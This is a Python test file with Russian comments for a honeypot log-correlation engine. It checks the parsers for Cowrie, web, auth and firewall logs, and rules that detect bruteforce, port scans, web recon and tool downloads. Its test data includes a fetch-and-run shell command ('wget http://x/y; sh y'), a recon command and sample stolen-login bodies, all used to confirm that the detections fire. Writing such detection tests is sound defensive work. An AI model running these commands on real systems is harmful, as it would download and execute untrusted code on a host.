"""Тесты парсеров и движка корреляции (без БД).

  docker run --rm -v "$PWD":/srv -w /srv python:3.12-slim sh -c "pip -q install pyyaml pytest && pytest -q tests"
"""
import json
from datetime import datetime, timedelta, timezone
from pathlib import Path

from app.correlation.engine import Engine
from app.parsers import parse_record

RULES = Path(__file__).resolve().parent.parent / "rules"
T0 = datetime(2026, 12, 1, 10, 0, tzinfo=timezone.utc)
_id = iter(range(1, 10**6))


def cowrie(eventid, ip="1.2.3.4", sec=0, **kw):
    rec = {"eventid": eventid, "src_ip": ip, "session": "s1", "protocol": "ssh",
           "timestamp": (T0 + timedelta(seconds=sec)).isoformat()}
    rec.update(kw)
    ev = parse_record({"source": "cowrie", "line": json.dumps(rec)}, "t")
    if ev:
        ev.id = next(_id)
    return ev


def angie(uri, ip="1.2.3.4", sec=0, method="GET", body="-"):
    rec = {"ts": (T0 + timedelta(seconds=sec)).isoformat(), "ip": ip, "method": method, "uri": uri,
           "status": "200", "ua": "x", "body": body, "server_port": "80"}
    ev = parse_record({"source": "angie", "line": json.dumps(rec)}, "t")
    ev.id = next(_id)
    return ev


def nft(port, ip="5.6.7.8", sec=0):
    msg = "SOCLAB-NEW IN=eth0 SRC=%s DST=9.9.9.9 PROTO=TCP SPT=1 DPT=%d" % (ip, port)
    us = int((T0 + timedelta(seconds=sec)).timestamp() * 1e6)
    ev = parse_record({"source": "nftables", "data": {"MESSAGE": msg, "__REALTIME_TIMESTAMP": str(us)}}, "t")
    ev.id = next(_id)
    return ev


def engine():
    e = Engine(RULES)
    e.reload()
    assert not e.errors, e.errors
    return e


def fired(hits):
    return {h.rule.id for h in hits}


# ---------------------------------------------------------------- парсеры
def test_cowrie_parser():
    ev = cowrie("cowrie.login.failed", username="root", password="x")
    assert (ev.source, ev.event_type, ev.dst_port, ev.username) == ("cowrie", "login.failed", 22, "root")
    assert cowrie("cowrie.client.kex") is None  # шумные служебные записи пропускаются


def test_angie_parser_extracts_credentials():
    ev = angie("/wp-login.php", method="POST", body="log=admin&pwd=secret&wp-submit=1")
    assert ev.event_type == "http.login_attempt"
    assert (ev.username, ev.password) == ("admin", "secret")


def test_auth_and_nft_parsers():
    a = parse_record({"source": "auth", "line": "2026-12-01T10:00:00+03:00 h sshd[1]: Failed publickey for invalid user oracle from 9.8.7.6 port 4444 ssh2"}, "t")
    assert (a.event_type, a.src_ip, a.username, a.dst_port) == ("auth.failed", "9.8.7.6", "oracle", 22022)
    n = nft(3389)
    assert (n.event_type, n.dst_port, n.src_ip) == ("net.connect", 3389, "5.6.7.8")


def test_broken_line_is_skipped():
    assert parse_record({"source": "cowrie", "line": "{не json"}, "t") is None


# ---------------------------------------------------------------- правила
def test_bruteforce_threshold():
    e = engine()
    hits = e.process([cowrie("cowrie.login.failed", sec=i) for i in range(4)])
    assert "bruteforce" not in fired(hits)
    hits = e.process([cowrie("cowrie.login.failed", sec=5)])
    assert "bruteforce" in fired(hits)


def test_bruteforce_window_expires():
    e = engine()
    hits = e.process([cowrie("cowrie.login.failed", ip="2.2.2.2", sec=i * 30) for i in range(5)])
    assert "bruteforce" not in fired(hits)   # 5 попыток, но растянуты на 2 минуты


def test_sequence_failed_then_success():
    e = engine()
    hits = e.process([cowrie("cowrie.login.failed", ip="3.3.3.3"), cowrie("cowrie.login.success", ip="3.3.3.3", sec=10)])
    assert {"bruteforce_success", "honeypot_login"} <= fired(hits)
    # успех без предшествующего отказа — не последовательность
    hits = engine().process([cowrie("cowrie.login.success", ip="4.4.4.4")])
    assert "bruteforce_success" not in fired(hits)


def test_tool_download_and_recon():
    e = engine()
    hits = e.process([cowrie("cowrie.command.input", input="cd /tmp; wget http://x/y; sh y")])
    assert "tool_download" in fired(hits)
    hits = e.process([cowrie("cowrie.command.input", input="cat /proc/cpuinfo | grep name")])
    assert "recon_commands" in fired(hits)
    hits = e.process([cowrie("cowrie.command.input", input="echo hello")])
    assert not fired(hits) & {"tool_download", "recon_commands"}


def test_port_scan_distinct_ports():
    e = engine()
    hits = e.process([nft(22, sec=i) for i in range(20)])          # 20 раз один порт — не скан
    assert "port_scan" not in fired(hits)
    hits = e.process([nft(p, ip="7.7.7.7", sec=1) for p in range(1000, 1010)])
    assert "port_scan" in fired(hits)


def test_web_recon_and_multi_vector():
    e = engine()
    hits = e.process([angie("/.env", ip="8.8.4.4")])
    assert "web_recon" in fired(hits) and "multi_vector" not in fired(hits)
    hits = e.process([cowrie("cowrie.session.connect", ip="8.8.4.4", sec=60)])
    assert "multi_vector" in fired(hits)
    hits = engine().process([angie("/", ip="1.1.1.1"), cowrie("cowrie.session.connect", ip="1.1.1.1", sec=900)])
    assert "multi_vector" not in fired(hits)  # вне окна 10 минут


def test_disabled_rule_does_not_fire():
    e = engine()
    e.set_enabled("honeypot_login", False)
    assert "honeypot_login" not in fired(e.process([cowrie("cowrie.login.success", ip="6.6.6.6")]))
